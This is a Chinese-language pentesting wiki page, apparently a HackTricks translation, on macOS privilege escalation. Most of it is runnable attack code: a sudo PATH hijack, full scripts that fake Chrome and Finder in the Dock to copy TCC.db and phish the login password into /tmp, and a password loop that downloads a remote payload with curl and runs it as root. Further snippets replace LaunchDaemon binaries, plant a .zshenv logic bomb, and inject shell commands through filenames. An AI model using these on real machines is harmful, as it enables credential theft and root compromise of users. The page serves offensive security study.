# <span class="translation-source-anchor" id="macos-privilege-escalation"></span>macOS 权限提升

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tcc-privilege-escalation"></span>TCC 权限提升

如果你是来查找 TCC 权限提升内容的，请前往：


{{#ref}}
macos-security-protections/macos-tcc/
{{#endref}}

## <span class="translation-source-anchor" id="linux-privesc"></span>Linux 权限提升

许多适用于 Linux 或其他类 Unix 系统的权限提升技术，也适用于 macOS。请参阅：


{{#ref}}
../../linux-hardening/linux-basics/linux-privilege-escalation/README.md
{{#endref}}

## <span class="translation-source-anchor" id="user-interaction"></span>用户交互

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Sudo 劫持

你可以在[Linux 权限提升文章中的 Sudo 劫持技术](../../linux-hardening/linux-basics/linux-privilege-escalation/index.html#sudo-hijacking)找到原始内容。

不过，macOS 在用户执行 **`sudo`** 时会**保留**其 **`PATH`**。这意味着，要实现这种攻击，另一种方法是**劫持其他二进制文件**，让受害者在**运行 sudo 时**执行它们：

```bash
# Let's hijack ls in /opt/homebrew/bin, as this is usually already in the users PATH
cat > /opt/homebrew/bin/ls <<'EOF'
#!/bin/bash
if [ "$(id -u)" -eq 0 ]; then
    whoami > /tmp/privesc
fi
/bin/ls "$@"
EOF
chmod +x /opt/homebrew/bin/ls

# victim
sudo ls
```

请注意，使用终端的用户很可能**安装了 Homebrew**。因此，可以劫持 **`/opt/homebrew/bin`** 中的二进制文件。

### <span class="translation-source-anchor" id="dock-impersonation"></span>冒充 Dock 应用

通过一些**社会工程**手段，你可以在 Dock 中**冒充例如 Google Chrome**，并实际执行自己的脚本：

{{#tabs}}
{{#tab name="Chrome Impersonation"}}
一些建议：

- 检查 Dock 中是否有 Chrome；如果有，**移除**该图标，并在 Dock 数组的相同位置**添加**这个**伪造的** **Chrome 图标**。

<details>
<summary>Chrome Dock 冒充脚本</summary>

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%Chrome%';

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
cat > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /Applications/Google\\\\ Chrome.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Enter your password to update Google Chrome:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"Applications:Google Chrome.app:Contents:Resources:app.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c -o /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome
rm -rf /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << 'EOF' > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}

{{#tab name="Finder Impersonation"}}
一些建议：

- 你**无法从 Dock 中移除 Finder**，所以如果要把它添加到 Dock，可以将伪造的 Finder 放在真实 Finder 旁边。为此，你需要**将伪造的 Finder 图标添加到 Dock 数组的开头**。
- 另一种做法是不把它放到 Dock 中，而是直接打开它；“Finder 请求控制 Finder”并不算奇怪。
- 另一种**无需输入密码即可提升为 root 权限**、且不会弹出难看的对话框的方法，是让 Finder 确实为执行特权操作而请求输入密码：
  - 让 Finder 将一个新的 **`sudo`** 文件复制到 **`/etc/pam.d`**（要求输入密码的提示会显示“Finder 想要复制 sudo”）
  - 让 Finder 复制一个新的**授权插件**（你可以控制文件名，这样要求输入密码的提示就会显示“Finder 想要复制 Finder.bundle”）

<details>
<summary>Finder Dock 冒充脚本</summary>

```bash
#!/bin/sh

# THIS REQUIRES Finder TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%finder%';

rm -rf /tmp/Finder.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Finder.app/Contents/MacOS
mkdir -p /tmp/Finder.app/Contents/Resources

# Payload to execute
cat > /tmp/Finder.app/Contents/MacOS/Finder.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /System/Library/CoreServices/Finder.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Finder needs to update some components. Enter your password:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"System:Library:CoreServices:Finder.app:Contents:Resources:Finder.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Finder.app/Contents/MacOS/Finder.c -o /tmp/Finder.app/Contents/MacOS/Finder
rm -rf /tmp/Finder.app/Contents/MacOS/Finder.c

chmod +x /tmp/Finder.app/Contents/MacOS/Finder

# Info.plist
cat << 'EOF' > /tmp/Finder.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Finder</string>
    <key>CFBundleIdentifier</key>
    <string>com.apple.finder</string>
    <key>CFBundleName</key>
    <string>Finder</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Finder
cp /System/Library/CoreServices/Finder.app/Contents/Resources/Finder.icns /tmp/Finder.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Finder.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="password-prompt-phishing--sudo-reuse"></span>密码提示钓鱼 + sudo 复用

恶意软件经常滥用用户交互来**获取可用于 sudo 的密码**，并以编程方式重复使用。常见流程：

1. 使用 `whoami` 确定已登录用户。
2. **循环提示输入密码**，直到 `dscl . -authonly "$user" "$pw"` 返回成功。
3. 缓存凭据（例如 `/tmp/.pass`），并使用 `sudo -S`（通过标准输入传递密码）执行特权操作。

最简操作链示例：

```bash
user=$(whoami)
while true; do
  read -s -p "Password: " pw; echo
  dscl . -authonly "$user" "$pw" && break
done
printf '%s\n' "$pw" > /tmp/.pass
curl -o /tmp/update https://example.com/update
printf '%s\n' "$pw" | sudo -S xattr -c /tmp/update && chmod +x /tmp/update && /tmp/update
```

随后，窃取的密码可用于**清除 Gatekeeper 隔离属性（使用 `xattr -c`）**、复制 LaunchDaemons 或其他特权文件，以及以非交互方式运行后续阶段。<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="validating-captured-passwords-through-pam"></span>通过 PAM 验证捕获的密码

外观类似原生界面的安全文本提示框可以收集候选账户密码，并通过进程内的 PAM 进行验证，而无需启动 `dscl`、`security` 或 `osascript`。调用方使用 `pam_start` 启动 PAM 事务，通过对话回调函数提供候选密码，调用 `pam_authenticate`，并使用 `pam_end` 结束事务。验证失败时可以返回密码输入框；验证成功则确认密码，无需启动单独的验证进程。仅进行 PAM 身份验证**不会**提升调用方权限，也不会授权其执行特权操作。<sup>[[9]](#references)[[10]](#references)</sup>

如果登录密码与钥匙串密码相同，捕获的密码也可能用于需要当前钥匙串密码的操作；请参阅[钥匙串 ACL 和分区列表限制](../macos-red-teaming/macos-keychain.md)。<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="newer-macos-specific-vectors-20232026"></span>较新的 macOS 专属攻击向量（2023–2026）

### <span class="translation-source-anchor" id="deprecated-authorizationexecutewithprivileges-still-usable"></span>已弃用的 `AuthorizationExecuteWithPrivileges` 仍可使用

`AuthorizationExecuteWithPrivileges` 在 10.7 中已弃用，但**在 Sonoma/Sequoia 上仍然有效**。许多商业更新程序会使用不受信任的路径调用 `/usr/libexec/security_authtrampoline`。如果目标二进制文件可由普通用户写入，就可以植入木马并借助合法提示框执行操作：

```bash
# find vulnerable helper calls
log stream --info --predicate 'eventMessage CONTAINS "security_authtrampoline"'

# replace expected helper
cp /tmp/payload /Users/me/Library/Application\ Support/Target/helper
chmod +x /Users/me/Library/Application\ Support/Target/helper
# when the app updates, the root prompt spawns your payload
```

结合**上述伪装技巧**，呈现可信的密码对话框。


### <span class="translation-source-anchor" id="privileged-helper--xpc-triage"></span>特权辅助程序 / XPC 排查

许多现代第三方 macOS 提权漏洞都遵循相同模式：一个**以 root 身份运行的 LaunchDaemon**从**Mach/XPC 服务**公开服务，该服务位于 **`/Library/PrivilegedHelperTools`**；随后，辅助程序要么**不验证客户端**， 要么**验证得太晚**（PID 竞态），要么公开一个**root 方法**，该方法会使用**用户可控的路径/脚本**。许多近期 VPN 客户端、游戏启动器和更新程序的辅助程序漏洞都属于这一类。<sup>[[2]](#references)</sup>

快速排查清单：

```bash
ls -l /Library/PrivilegedHelperTools /Library/LaunchDaemons
plutil -p /Library/LaunchDaemons/*.plist 2>/dev/null | rg 'MachServices|Program|ProgramArguments|Label'
for f in /Library/PrivilegedHelperTools/*; do
  echo "== $f =="
  codesign -dvv --entitlements :- "$f" 2>&1 | rg 'identifier|TeamIdentifier|com.apple'
  strings "$f" | rg 'NSXPC|xpc_connection|AuthorizationCopyRights|authTrampoline|/Applications/.+\.sh'
done
```

特别留意以下辅助程序：

- 在卸载**后仍继续接受请求**，因为相应作业仍在 `launchd` 中加载
- 执行脚本或读取位于 **`/Applications/...`** 或其他非 root 用户可写路径中的配置
- 依赖基于 **PID** 或仅基于 **bundle-id** 的对等方验证，而这些验证可能存在竞态条件

有关辅助程序授权漏洞的更多详情，请查看[此页面](macos-proces-abuse/macos-ipc-inter-process-communication/macos-xpc/macos-xpc-authorization.md)。

### <span class="translation-source-anchor" id="filesystem-paths-passed-to-a-root-shell"></span>传递给 root shell 的文件系统路径

具有特权的文件监控代理可能会将普通文件创建转变为代码执行：如果它把事件的 `srcFile` 或 `trgfile` 路径格式化为命令，并通过 `NSTask` 以 `/bin/bash -c` 运行，就会出现这种情况。据报告，在 Proofpoint ITM macOS 代理 4.4.3.148–5.0.1 版本中，当 OneDrive 已知文件夹移动 (KFM) 报告受管理的 `~/Documents` 或 `~/Desktop` 下发生更改时，root FAM 服务会执行此操作。在路径两侧加上双引号**并不能**保护它：Bash 仍会对双引号内的 `$(...)` 和反引号进行求值。<sup>[[11]](#references)</sup>

进行经授权的测试时，请确认 FAM 以 root 身份运行，并能接收来自 OneDrive KFM 管理目录的事件。受控文件名必须按字面包含 shell 语法，且不能在创建该文件的 shell 中执行这些语法。文件名不能包含 `/`，因此，包含路径的替换语法不能用作单个文件名。请验证服务的有效身份，而不要根据标记文件的所有权推断身份。<sup>[[11]](#references)</sup>

**无效的文件名探测：** 以下示例不会创建预期文件。字面替换语法中的 `/` 会被视为路径分隔符，而不是文件名的一部分，因此，最终的读取操作无法证明代码以 root 身份执行。<sup>[[11]](#references)</sup>

```bash
touch "$HOME/Documents/"'$(id > /tmp/fam-root-proof)'
cat /tmp/fam-root-proof
```

在 Microsoft Information Protection (MIP) 检查 `.docx`、`.xlsx` 和 `.pptx` 文件的标签时，也出现了相同的路径传入 shell 错误：`OITMIPLabels.initWithFile:` 为 `/usr/bin/file` 构造了 shell 命令， 而 `getXMLFromDoc:` 则为 `unzip -p` 和 `docProps/custom.xml` 构造了 shell 命令。这是**同一注入的另一种触发方式**，而非独立的利用原语；测试前请确认标签处理功能确实会处理受控文件。<sup>[[11]](#references)</sup>

进行二进制审查时，请检查 ARM64 Mach-O 代理中 `NSTask setLaunchPath:` 的调用位置，追踪 `/bin/bash` 字符串的使用，并将 `NSString stringWithFormat:` 的参数追溯到文件系统事件或文档路径。使用 `fs_usage` 关联文件创建、FileProvider 交付和服务处理过程。据报告，这些方法采用了相同的 shell 启动模式；有关追踪基础知识，请参阅 [macOS 应用检查](macos-apps-inspecting-debugging-and-fuzzing/index.html#fs_usage)。<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="packagekit-script-environment-inheritance-cve-2024-27822"></span>PackageKit 脚本环境继承（CVE-2024-27822）

在 Apple 于 **Sonoma 14.5**、**Ventura 13.6.7** 和 **Monterey 12.7.5** 中修复此问题之前， 用户发起的安装若通过 **`Installer.app`** / **`PackageKit.framework`** 进行，可能会以 root 身份在当前用户的环境中执行 **PKG 脚本**。这意味着，使用 **`#!/bin/zsh`** 的软件包会加载攻击者的 **`~/.zshenv`**，并在受害者安装软件包时以 **root** 身份运行它。<sup>[[3]](#references)</sup>

这作为一种**逻辑炸弹**尤其值得关注：你只需先取得用户账户的立足点，并获得可写的 Shell 启动文件，然后等待用户执行任何易受攻击的 **基于 zsh** 的安装程序即可。这通常**不**适用于 **MDM/Munki** 部署，因为这些部署是在 root 用户的环境中运行的。<sup>[[3]](#references)</sup>

```bash
# inspect a vendor pkg for shell-based install scripts
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec head -n1 {} \;
rg -n '^#!/bin/(zsh|bash)' /tmp/target-pkg

# logic bomb example for vulnerable zsh-based installers
echo 'id > /tmp/pkg-root' >> ~/.zshenv
```

如果你想深入了解针对安装程序的滥用手法，也可以查看[此页面](macos-files-folders-and-binaries/macos-installers-abuse.md)。

### <span class="translation-source-anchor" id="installer-destination-collision-via-localized"></span>通过 `.localized` 造成安装目标冲突

某些第三方安装程序会注册一个 root LaunchDaemon，其可执行文件通过固定路径 `/Applications/Target.app` 引用。如果攻击者能先创建该应用包，并使用**不同的 bundle 标识符**，Installer 可能会保留这个诱饵包，并将真正的应用放到 `/Applications/Target.localized/Target.app`。该守护进程仍指向原始路径。因此，诱饵包中的攻击者控制的可执行文件之后可能会以 root 身份运行。<sup>[[8]](#references)</sup>

关键的先决条件包括：<sup>[[8]](#references)</sup>

1. 攻击者能够创建或控制预期的应用路径。
2. 软件包不会移除发生冲突的应用包。
3. 特权任务使用该应用包中的硬编码路径。
4. 用户或 MDM 工作流安装软件包并注册该任务。

查找被重新定位的应用包，然后使用下一节中的枚举循环检查 LaunchDaemon 的目标：<sup>[[8]](#references)</sup>

```bash
find /Applications -type d -name '*.localized' -prune -print
for app in /Applications/*.app; do
  [ -d "$app" ] && stat -f '%Su:%Sg %Sp %N' "$app"
done
```

更安全的安装程序会解析应用包的最终位置，并将特权可执行文件保存在 root 所有的位置，例如 `/Library/PrivilegedHelperTools`。注册或启动任务前，还应验证所有权和代码签名。<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="writable-launchdaemon-target-hijack"></span>劫持可写的 LaunchDaemon 目标

LaunchDaemon 的 plist 可能归 root 所有，但其 `Program` 或 `ProgramArguments` 的第一个条目却指向用户可写的目录。检查**整个路径**，而不只是可执行文件的权限。如果父目录可写，攻击者可能会重命名一个归 root 所有的可执行文件，并在同一路径创建替代文件。下次任务启动时，替代文件将以 root 身份运行。重启或正常重启服务就足以触发。攻击者无需权限即可在系统域中运行 `launchctl bootstrap`。<sup>[[7]](#references)</sup>

首先枚举每个目标及其直接父级：<sup>[[7]](#references)</sup>

```bash
for p in /Library/LaunchDaemons/*.plist; do
  target=$(plutil -extract Program raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] ||
    target=$(plutil -extract ProgramArguments.0 raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] || continue
  printf '\n%s -> %s\n' "$p" "$target"
  ls -ld "$target" "$(dirname "$target")" 2>/dev/null
done
```

如果文件或其父级可写，请保留原始二进制文件，并将该路径替换为可执行载荷。然后等待已加载的守护进程重新启动。<sup>[[7]](#references)</sup>

```bash
target=/path/from/the/plist
mv "$target" "$target.real"
cp /tmp/payload "$target"
chmod 755 "$target"
```

### <span class="translation-source-anchor" id="xnu-smr-credential-pointer-race-cve-2025-24118"></span>XNU SMR 凭据指针竞态（CVE-2025-24118）

存在漏洞的 `kauth_cred_proc_update` 路径使用非原子的 `zalloc_ro_mut` API 更新 `proc_ro.p_ucred`，而 SMR 读取者在未加锁的情况下读取该指针。公开的触发方式使用经过特殊准备的 setgid 二进制文件。一个线程在真实组 ID 和有效组 ID 之间切换，同时另一个线程反复进入诸如 `getgid()` 之类的系统调用。<sup>[[4]](#references)</sup>

```c
// Writer thread inside a setgid binary
while (1) {
    setgid(real_gid);
    setgid(effective_gid);
}
// Reader thread
while (1) observed_gid = getgid();
```

应将其视为一种**竞态原语**，而非现成的 root 漏洞利用程序。已发布的 PoC 展示了凭据指针撕裂的情况，通常会导致内核崩溃。研究人员仅在 Intel 平台上复现了该损坏，并未提供对生成的凭据对象进行确定性控制的方法。Apple 在 macOS 15.3 中将更新方式改为原子指针交换。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-migraine-cve-2023-32369"></span>通过迁移助理绕过 SIP（“Migraine”，CVE-2023-32369）

即使已经获得 root 权限，SIP 仍会阻止对系统位置的写入。**Migraine** 漏洞滥用迁移助理权限 `com.apple.rootless.install.heritable`，生成一个继承 SIP 绕过能力的子进程，并覆盖受保护的路径（例如 `/System/Library/LaunchDaemons`）。<sup>[[5]](#references)</sup>攻击链：

1. 在运行中的系统上获得 root 权限。
2. 通过精心构造的状态触发 `systemmigrationd`，使其运行攻击者控制的二进制文件。
3. 利用继承的权限修补受 SIP 保护的文件，即使重启后也能持续生效。

### <span class="translation-source-anchor" id="nspredicatexpc-expression-smuggling-cve-2023-2353023531-bug-class"></span>NSPredicate/XPC 表达式注入（CVE-2023-23530/23531 漏洞类别）

多个 Apple 守护进程通过 XPC 接收 **NSPredicate** 对象，却只验证由攻击者控制的 `expressionType` 字段。通过构造可执行任意选择器的谓词，可以在 root/system XPC 服务中实现**代码执行**（例如 `coreduetd`、`contextstored`）。如果与初始的应用沙盒逃逸结合使用，即可**无需用户提示便提升权限**。查找会反序列化谓词且缺少健壮访问器的 XPC 端点。<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="tcc---root-privilege-escalation"></span>TCC - Root 权限提升

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - mount_apfs TCC 绕过与权限提升

**任何用户**（即使是非特权用户）都可以使用 `-o noowners` 创建并挂载 Time Machine 快照，**访问该快照中的所有文件**，绕过实时宗卷上的所有权检查。所需的唯一权限是：所用应用（例如 `Terminal`）拥有**完全磁盘访问权限**（`kTCCServiceSystemPolicyAllfiles`）。

命令和完整说明请参阅 TCC 绕过页面：

{{#ref}}
macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md
{{#endref}}

## <span class="translation-source-anchor" id="sensitive-information"></span>敏感信息

这可能有助于提升权限：


{{#ref}}
macos-files-folders-and-binaries/macos-sensitive-locations.md
{{#endref}}

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Pentest Partners - 2025：信息窃取恶意软件之年](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [CVE-2024-30165：适用于 macOS 的 AWS Client VPN 本地权限提升](https://blog.emkay64.com/macos/CVE-2024-30165-finding-and-exploiting-aws-client-vpn-on-macos-for-local-privilege-escalation/)
- [3] [CVE-2024-27822：macOS PackageKit 权限提升](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [4] [TRAVERTINE：CVE-2025-24118](https://jprx.io/cve-2025-24118/)
- [5] [Microsoft“偏头痛”SIP 绕过（CVE-2023-32369）](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [6] [Trellix Advanced Research Center：macOS 和 iOS 上的一类新型权限提升漏洞（CVE-2023-23530/23531）](https://www.trellix.com/en-sg/blogs/research/trellix-advanced-research-center-discovers-a-new-privilege-escalation-bug-class-on-macos-and-ios/)
- [7] [劫持 LaunchDaemon：通过不安全的文件夹权限实现权限提升和持久化](https://bradleyjkemp.dev/post/launchdaemon-hijacking/)
- [8] [通过 .localized 目录在 macOS 上实现本地权限提升](https://theevilbit.github.io/posts/localized/)
- [9] [Jamf Threat Labs - PamStealer：伪装成剪贴板管理器应用的 macOS 恶意软件](https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust/)
- [10] [Kaspersky Securelist - 深入剖析 MacSync](https://securelist.com/macsync-new-version/121383/)
- [11] [Bishop Fox - Proofpoint ITM macOS 通过 FAM 实现的 root 命令注入](https://bishopfox.com/blog/proofpoint-itm-4-4-3-148-5-0-1)
